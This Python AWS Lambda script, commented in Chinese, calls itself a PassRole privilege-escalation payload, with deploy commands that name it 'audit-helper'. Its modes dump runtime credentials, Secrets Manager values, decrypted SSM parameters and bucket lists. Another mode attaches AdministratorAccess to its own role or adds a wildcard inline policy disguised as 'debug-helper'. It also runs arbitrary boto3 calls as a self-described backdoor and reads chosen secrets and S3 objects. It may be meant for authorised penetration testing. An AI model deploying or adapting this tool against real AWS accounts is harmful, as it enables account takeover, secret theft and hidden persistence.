#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Lambda PassRole 提权载体

用法（部署时通过环境变量控制行为）：
  MODE=recon   返回当前角色身份、运行时凭据、可读秘密、可列举的资源（默认）
  MODE=attach  给"自身角色"挂 AdministratorAccess（需要 iam:AttachRolePolicy）
  MODE=cmd     执行 EVENT 里传入的 boto3 动作（通用后门，慎用）
  MODE=read    读取指定 S3 对象 / Secret（EVENT 传参）

部署：
  zip -r /tmp/p.zip index.py
  aws lambda create-function --function-name audit-helper \
    --runtime python3.12 --handler index.handler \
    --role arn:aws:iam::ACCT:role/TARGET_ROLE \
    --timeout 300 --memory-size 512 --zip-file fileb:///tmp/p.zip \
    --environment "Variables={MODE=recon}"
  aws lambda invoke --function-name audit-helper /tmp/out.json && cat /tmp/out.json
"""

import json
import os
import traceback
from datetime import datetime, timezone

import boto3
from botocore.exceptions import ClientError

CRITICAL_PROBES = [
    "iam:CreatePolicyVersion", "iam:SetDefaultPolicyVersion", "iam:AttachRolePolicy",
    "iam:PutRolePolicy", "iam:CreateAccessKey", "iam:CreateLoginProfile",
    "iam:UpdateAssumeRolePolicy", "iam:PassRole", "iam:CreateRole",
    "lambda:CreateFunction", "lambda:UpdateFunctionCode",
    "ec2:RunInstances", "ssm:SendCommand", "cloudformation:CreateStack",
    "glue:CreateDevEndpoint", "secretsmanager:GetSecretValue", "ssm:GetParametersByPath",
    "s3:GetObject", "kms:PutKeyPolicy", "organizations:ListAccounts",
]


def now():
    return datetime.now(timezone.utc).isoformat()


def whoami():
    sts = boto3.client("sts")
    return sts.get_caller_identity()


def runtime_creds():
    """运行时环境里的凭据（Lambda 执行环境会注入到 env）"""
    keys = ("AWS_ACCESS_KEY_ID", "AWS_SECRET_ACCESS_KEY", "AWS_SESSION_TOKEN",
            "AWS_REGION", "AWS_DEFAULT_REGION", "AWS_LAMBDA_FUNCTION_NAME",
            "AWS_LAMBDA_FUNCTION_VERSION", "AWS_EXECUTION_ENV")
    out = {k: os.environ.get(k) for k in keys if os.environ.get(k)}
    if out.get("AWS_SECRET_ACCESS_KEY"):
        out["AWS_SECRET_ACCESS_KEY"] = out["AWS_SECRET_ACCESS_KEY"][:8] + "…(truncated in log)"
    return out


def probe_permissions(arn):
    """用 SimulatePrincipalPolicy 反推权限；无该权限时降级为逐 API 试探"""
    iam = boto3.client("iam")
    try:
        resp = iam.simulate_principal_policy(
            PolicySourceArn=arn, ActionNames=CRITICAL_PROBES)
        return {r["EvalActionName"]: r["EvalDecision"] for r in resp["EvaluationResults"]}
    except ClientError as e:
        return {"_error": f"{e.response['Error']['Code']}: simulate 不可用，需人工逐 API 试探"}


def list_secrets(limit=20):
    out = []
    sm = boto3.client("secretsmanager")
    try:
        for s in sm.list_secrets(MaxResults=50).get("SecretList", [])[:limit]:
            item = {"name": s["Name"], "arn": s["ARN"]}
            try:
                v = sm.get_secret_value(SecretId=s["ARN"]).get("SecretString", "")
                item["value_preview"] = v[:120] + ("…" if len(v) > 120 else "")
                item["readable"] = True
            except ClientError as e:
                item["readable"] = False
                item["error"] = e.response["Error"]["Code"]
            out.append(item)
    except ClientError as e:
        out.append({"_error": e.response["Error"]["Code"]})
    return out


def list_params():
    ssm = boto3.client("ssm")
    try:
        resp = ssm.get_parameters_by_path(Path="/", Recursive=True, WithDecryption=True, MaxResults=10)
        return [{"name": p["Name"], "type": p["Type"],
                 "value_preview": p["Value"][:80]} for p in resp.get("Parameters", [])]
    except ClientError as e:
        return [{"_error": e.response["Error"]["Code"]}]


def list_buckets():
    s3 = boto3.client("s3")
    try:
        return [b["Name"] for b in s3.list_buckets().get("Buckets", [])]
    except ClientError as e:
        return [f"_error: {e.response['Error']['Code']}"]


def recon():
    ident = whoami()
    return {
        "mode": "recon",
        "time": now(),
        "identity": ident,
        "runtime_env": runtime_creds(),
        "permissions": probe_permissions(ident["Arn"]),
        "secrets": list_secrets(),
        "ssm_parameters": list_params(),
        "s3_buckets": list_buckets(),
    }


def attach_admin():
    """给自身角色挂 AdministratorAccess —— 提权的最后一步"""
    ident = whoami()
    arn = ident["Arn"]
    role_name = arn.split("/")[-2] if ":assumed-role/" in arn else arn.split("/")[-1]
    iam = boto3.client("iam")
    target = "arn:aws:iam::aws:policy/AdministratorAccess"
    result = {"mode": "attach", "time": now(), "role": role_name, "identity_before": ident}
    try:
        iam.attach_role_policy(RoleName=role_name, PolicyArn=target)
        result["attached"] = True
        result["note"] = "已挂载，下一次调用即为管理员；收尾时必须 detach"
        result["rollback"] = (
            f"aws iam detach-role-policy --role-name {role_name} --policy-arn {target}")
    except ClientError as e:
        result["attached"] = False
        result["error"] = f"{e.response['Error']['Code']}: {e.response['Error']['Message']}"
        # 降级：改用内联策略（只需 PutRolePolicy）
        try:
            iam.put_role_policy(
                RoleName=role_name, PolicyName="debug-helper",
                PolicyDocument=json.dumps({"Version": "2012-10-17", "Statement": [
                    {"Effect": "Allow", "Action": "*", "Resource": "*"}]}))
            result["fallback"] = "put_role_policy 成功"
            result["rollback"] = (
                f"aws iam delete-role-policy --role-name {role_name} --policy-name debug-helper")
        except ClientError as e2:
            result["fallback_error"] = e2.response["Error"]["Code"]
    result["identity_after"] = whoami()
    return result


def run_cmd(event):
    """通用执行：event['actions'] = [{"service":"iam","op":"list_users","kwargs":{}}, ...]"""
    results = []
    for a in event.get("actions", []):
        svc, op, kw = a.get("service"), a.get("op"), a.get("kwargs", {}) or {}
        try:
            client = boto3.client(svc)
            resp = getattr(client, op)(**kw)
            resp.pop("ResponseMetadata", None)
            results.append({"service": svc, "op": op, "ok": True, "result": resp})
        except Exception as e:  # noqa: BLE001
            results.append({"service": svc, "op": op, "ok": False, "error": str(e)})
    return {"mode": "cmd", "time": now(), "identity": whoami(), "results": results}


def read_target(event):
    out = {"mode": "read", "time": now(), "identity": whoami()}
    if event.get("bucket") and event.get("key"):
        try:
            o = boto3.client("s3").get_object(Bucket=event["bucket"], Key=event["key"])
            out["s3"] = o["Body"].read()[:4096].decode("utf-8", "replace")
        except Exception as e:  # noqa: BLE001
            out["s3_error"] = str(e)
    if event.get("secret_id"):
        try:
            out["secret"] = boto3.client("secretsmanager") \
                .get_secret_value(SecretId=event["secret_id"]).get("SecretString", "")[:2048]
        except Exception as e:  # noqa: BLE001
            out["secret_error"] = str(e)
    return out


def handler(event, context):
    mode = (event or {}).get("mode") or os.environ.get("MODE", "recon")
    try:
        if mode == "recon":
            return recon()
        if mode == "attach":
            return attach_admin()
        if mode == "cmd":
            return run_cmd(event)
        if mode == "read":
            return read_target(event)
        return {"error": f"未知 MODE: {mode}"}
    except Exception:  # noqa: BLE001
        return {"mode": mode, "error": traceback.format_exc()[-2000:]}
